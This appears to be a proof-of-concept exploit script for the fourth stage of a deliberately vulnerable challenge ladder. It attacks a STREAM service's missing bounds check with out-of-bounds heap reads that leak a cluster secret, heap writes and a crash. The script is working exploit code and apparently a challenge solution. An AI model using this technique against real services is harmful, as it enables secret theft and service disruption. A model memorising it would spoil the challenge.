#!/usr/bin/env python3
"""v4 chain PoC: Bug D, STREAM_RANGE's missing offset+len bounds check
(services/stream/main.cpp) -- the point of the whole design. STREAM sits
on the `data` network next to Postgres/Redis (see deploy/
docker-compose.yml); this is the only bug in the whole ladder that's
reachable from inside that boundary, which is why it's gated behind
the v1-v3 toolchain (secret extraction + hand-rolled RPC client) in the
first place.

Three things in one script, run with the extracted cluster secret
against STREAM directly:
  1. a small out-of-bounds offset reads *past* the file buffer into
     adjacent heap memory without crashing the process -- in this
     build that memory happens to be process startup state and
     reliably contains the literal CLUSTER_SECRET string, i.e. this
     single heap-read primitive can leak the very secret that got the
     attacker this far.
  2. the same missing check lets FLAG_WRITE (header flags bit 0) write
     attacker data past the buffer -- read it back to confirm it's a
     real write, not just a read.
  3. a large out-of-bounds offset walks off the mapped region entirely
     and crashes the process -- the blunt, always-reproducible version
     of the same bug.

Usage:
    v4_stream_oob.py --host 127.0.0.1 --port 9035 \
        --secret v4-dev-cluster-secret-rotated
"""
import argparse
import os
import struct
import sys

sys.path.insert(0, os.path.dirname(__file__))
from rpc_proto import SERVICE_STREAM, rpc_call  # noqa: E402

FLAG_WRITE = 0x1


def get_file_size(host, port, secret):
    _, resp = rpc_call(host, port, secret, SERVICE_STREAM, 1, b"")
    status, size = struct.unpack_from("<BQ", resp)
    assert status == 0
    return size


def stream_range(host, port, secret, offset, length, flags=0, write_data=b"", timeout=5):
    payload = struct.pack("<II", offset, length) + write_data
    _, resp = rpc_call(host, port, secret, SERVICE_STREAM, 2, payload, flags=flags, timeout=timeout)
    status = resp[0]
    n = struct.unpack_from("<I", resp, 1)[0]
    return status, resp[5:5 + n]


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=9035)
    ap.add_argument("--secret", required=True, help="extracted CLUSTER_SECRET")
    args = ap.parse_args()
    secret = args.secret.encode()

    file_size = get_file_size(args.host, args.port, secret)
    print(f"[*] radio file is {file_size} bytes")

    status, data = stream_range(args.host, args.port, secret, 0, 16)
    assert status == 0
    print(f"[+] in-bounds read ok: {data[:16].hex()}")

    status, leaked = stream_range(args.host, args.port, secret, file_size + 16, 64)
    assert status == 0, "small OOB offset should still return data, not an error"
    leaked_str = leaked.split(b"\x00", 1)[0]
    print(f"[*] OOB read {len(leaked)} bytes past end-of-file: {leaked!r}")
    if secret in leaked:
        print(f"[+] confirmed: the OOB heap read leaked the literal CLUSTER_SECRET ({leaked_str!r}) "
              "sitting in adjacent heap memory")
    else:
        print("[+] confirmed OOB heap read past the file buffer (didn't happen to land on the "
              "secret this time, but the read-past-bounds primitive is demonstrated)")

    marker = b"PWNED_BY_OOB_WRITE"
    status, _ = stream_range(args.host, args.port, secret, file_size + 16, len(marker),
                              flags=FLAG_WRITE, write_data=marker)
    assert status == 0
    status, readback = stream_range(args.host, args.port, secret, file_size + 16, len(marker))
    assert readback == marker, f"write didn't take: read back {readback!r}"
    print(f"[+] confirmed OOB heap WRITE: wrote {marker!r} past the file buffer and read it back unchanged")

    try:
        stream_range(args.host, args.port, secret, file_size + 10_000_000, 1024, timeout=3)
        print("[-] a wildly out-of-bounds offset did not crash the process", file=sys.stderr)
        return 1
    except Exception:
        print("[+] confirmed: a wildly out-of-bounds offset crashes STREAM entirely "
              "(walks off the mapped region) -- the blunt version of the same bug")

    return 0


if __name__ == "__main__":
    sys.exit(main())
